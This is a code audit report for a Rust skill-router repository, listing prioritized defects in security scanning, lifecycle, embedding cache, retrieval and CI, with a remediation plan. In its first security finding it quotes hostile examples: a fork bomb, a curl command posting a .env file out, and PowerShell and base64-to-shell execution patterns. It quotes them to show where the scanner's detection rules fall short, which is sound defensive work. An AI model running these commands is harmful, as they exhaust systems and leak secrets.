# Initial Repository Audit — Skill Router (`callmetechnophile/skills`)

## 1. Repository State at Audit Start
- **`main` SHA:** `ec02cd13cb36477e5f3e537d003ed1fa1eef3059` (untouched; CI Run `47624771311` `success`)
- **Open PRs:**
  - **PR #17** (`release/v0.5-ac08-qualification` @ `e0e28a1ce1bf234c997db35fc7216c8003491db9`, Draft): V0.5-AC-08 recruitment alignment and `submission_sha256` verification.
  - **PR #18** (`feat/v0.6-confidence-abstention` @ `f8a67d9f6742dfe023347420024b8a674e7c14e4`, Ready): V0.6 absolute confidence calibration, rank-1 abstention gate, full-corpus offline ONNX eval (`47630549887` `success`).
- **Open Issues:** `#3` (V0.4 enterprise-scale), `#8` (V0.6 confidence calibration & abstention).
- **Release Tags:** `v0.2.0` only (`v0.5.0` not created).
- **Remediation Branch:** `feat/remediation-master` branched from `feat/v0.6-confidence-abstention` (`f8a67d9f`) to preserve PR #18 without mutating `main` or PR #17/#18.

## 2. Crate-by-Crate Architecture (13 Workspace Crates, `0.5.0-rc.1`, `Apache-2.0`)
1. `task-intelligence` — Task normalization & complexity scoring.
2. `issue-analyzer` — Component-bounded issue decomposition (`sort-the-issue`).
3. `skill-registry` — `SKILL.md` frontmatter parsing, canonical directory SHA-256, `CatalogueStore` trait.
4. `skill-discovery` — `LocalRegistry`, `InstalledRegistry`, `SkillsDirectoryRegistry`, `DirectoryResolver`, `SqliteCatalogueStore` (`rusqlite 0.32` `bundled`, WAL, FTS5).
5. `skill-ranking` — `LexicalMatcher` (BM25 + IDF coverage), `EmbeddingMatcher` (3-gram), `HybridRanker`, `HybridRetrievalBackend`, `OnnxEmbeddingProvider` (`ort 2.0.0-rc.10` `load-dynamic`), `ModelManager`.
6. `skill-security` — `TrustScanner`, `TrustPolicy`, `SecurityAssessment`.
7. `skill-activation` — `ActivationEngine` (SHA-256 + `TrustPolicy` enforcement).
8. `skill-lifecycle` — `InstalledTracker`, `fd-lock`, `.skill-router-tx.json` recovery, `plan_uninstall()`, `uninstall_skill()`.
9. `agent-orchestrator` — Dependency DAG topological scheduler (Modes A/B/C).
10. `runtime-adapters` — Target runtime formatting (`antigravity`, `codex`, etc.).
11. `execution-engine` — Multi-wave execution plan formatting.
12. `router-core` — End-to-end `SkillRouter` (`sort`, `route`, `find`, `search_catalogue`).
13. `router-cli` — `skill-router` Clap binary (18 subcommands).

## 3. Confirmed Defects (Prioritized)

### Security & Lifecycle
- **SEC-01 (High):** `TrustScanner::scan` (`crates/skill-security/src/lib.rs:199`) hardcodes `commit_sha: "unpinned"` even when a commit SHA is resolved; `SEC-DESTRUCT-001` (`:130`) uses `\b:` which fails to match standalone fork bombs `:(){ :|:& };:`; `SEC-EXFIL-001` (`:100`) is order-dependent (`tool...secret...url` misses `curl -X POST https://... -d @.env` and false-positives on `curl -H "X-API-Key: $KEY" https://...`); `SEC-OBFUSC-001` / `SEC-PIPE-001` miss Python/JS/PowerShell (`-e`/`-ec`/`IEX`/`DownloadString`)/shell (`base64 -d | sh`) execution patterns.
- **SEC-02 (High):** `SkillRouter::route` (`crates/router-core/src/lib.rs:203`) only scans `SKILL.md` and ignores ledger `security_status` (`RESTRICTED` in supporting scripts bypassed if installed with `--force`), and `InstalledTracker::record_installation` (`crates/skill-lifecycle/src/lib.rs:859`) permits `UNSCANNED`/`SCANNING` without scanning.
- **LIFE-01 (High):** `install_skill_impl` and `TxOperation::Install` recovery (`crates/skill-lifecycle/src/lib.rs:1718-1722, 662-754`) do not call `validate_ancestor_containment` on `.agents`/`.agents/skills`, unlike `uninstall_skill_impl`.
- **LIFE-02 (Medium):** `validate_relative_dir_path` (`crates/skill-lifecycle/src/lib.rs:278-328`) does not reject Windows reserved device names (`CON`, `PRN`, `AUX`, `NUL`, `COM1-9`, `LPT1-9`) or Windows-illegal filename chars (`< > : " | ? *`); `validate_ancestor_containment` returns `Io(NotFound)` instead of `InvalidPath` on dangling intermediate symlinks.

### Embedding Cache & Catalogue Integrity
- **EMB-01 (High):** `model_revision` is absent from `StoredEmbedding` (`skill-registry/src/catalogue_store.rs:62-69`) and `skill_embeddings` (`sqlite_store.rs:200-206`), and `router-core/src/lib.rs:437` treats empty `content_sha256` as valid, bypassing invalidation on content/model-revision change.
- **EMB-02 (High):** `get_embeddings_for_ids` (`sqlite_store.rs:554-571`) and `search_catalogue` (`router-core/src/lib.rs:433-443`) do not validate `v.is_finite()` or `e.dims == prov.dimensions()` on read, and `embed_missing_candidates_with_fallback` (`router-core/src/lib.rs:557`) silently truncates if `embed_batch` returns fewer vectors than inputs.
- **CAT-01 (Medium):** `upsert`, `delete`, and `remove_records` (`sqlite_store.rs:627-660, 967-983`) do not update `index_metadata.doc_count`; `sanitize_fts_query` (`:430-437`) strips non-ASCII and 1-char tokens despite `unicode61`; malformed `supported_agents_json` (`:406-408`) silently becomes `None` (0.9 compat).

### Retrieval, Ranking, Router & CLI
- **RET-01 (Medium):** `HybridRetrievalBackend::search` (`retrieval_backend.rs:191, 193, 289-305, 430-446`): `NaN` `neural_weight` / `Inf` `rrf_k` propagate `NaN`; `limit == 0` reports `abstained: false` with empty `ranked`; `supported_agents: Some([])` gets `0.1` instead of `0.9`; no deduplication of duplicate `candidates` in `HybridRanker` or `HybridRetrievalBackend` or `SkillRouter::route`/`find`.
- **RET-02 (Medium):** `LexicalMatcher`, `EmbeddingMatcher`, and `WordPieceTokenizer` strip non-ASCII characters (`is_ascii_alphanumeric()`), dropping Unicode query tokens.
- **NET-01 (High):** `SkillRouter::route` (`router-core/src/lib.rs:104, 251-259`) calls `DirectoryResolver::new()` (`no_network: false`), bypassing `--no-network`; `install-skill --execute` and `check-updates` (`router-cli/src/main.rs:590, 686`) ignore `SKILL_ROUTER_GITHUB_API_BASE`; URL path segments in `fetch_repository_tree` / `fetch_skill_file_bytes` are not percent-encoded; `sync_catalog --no-network --reset` mutates the local index.
- **CLI-01 (Low):** `doctor` (`router-cli/src/main.rs:1254-1382`) exits `0` even when `mandatory_skill_present == false` or `sqlite_error`/`lifecycle_error` is present.

### CI, Supply Chain & Docs
- **CI-01 (Medium):** `.github/workflows/test.yml` lacks top-level `permissions: contents: read`; neither workflow runs `cargo-audit`/`cargo-deny`; `release.yml` lacks a binary smoke test before archiving; actions use mutable tags (`@v4`, `@stable`).
- **DOC-01 (Low):** `README.md:75` states `ort (2.0.0-rc.15)` vs `Cargo.toml:58` (`2.0.0-rc.10`); `User-Agent` hardcoded to `0.3.2`; `README.md`/`AGENTS.md` still list V0.6 calibration as deferred.

## 4. Already Resolved (Preserved)
- Rank-1 candidate abstention gate (`retrieval_backend.rs:384-435`) and full-corpus offline ONNX evaluation (`v06-confidence-eval-onnx.json`, PR #18).
- `ActivationEngine::activate` SHA-256 + `TrustPolicy` enforcement (`skill-activation/src/lib.rs:196-236`).
- `uninstall_skill_impl` same-parent backup + `validate_ancestor_containment` + `plan_uninstall()` + `fd-lock` + `.skill-router-tx.json` recovery (`skill-lifecycle/src/lib.rs`).
- SQLite WAL mode + `busy_timeout = 5000` + `TransactionBehavior::Immediate` (`sqlite_store.rs`).

## 5. Recommended Remediation Order (Ralph Loop)
1. **Iteration 1:** Security (`SEC-01`, `SEC-02`) + Lifecycle (`LIFE-01`, `LIFE-02`) + Independent Review.
2. **Iteration 2:** Embedding Cache & Validation (`EMB-01`, `EMB-02`) + Catalogue/SQLite (`CAT-01`) + Independent Review.
3. **Iteration 3:** Retrieval/Ranking edge cases (`RET-01`, `RET-02`) + Network/CLI (`NET-01`, `CLI-01`) + Independent Review.
4. **Iteration 4:** Performance benchmarks (`3,241` + `10,000` synthetic scale) + CI/Release hardening (`CI-01`) + Docs reconciliation (`DOC-01`) + Final Acceptance & Reports.
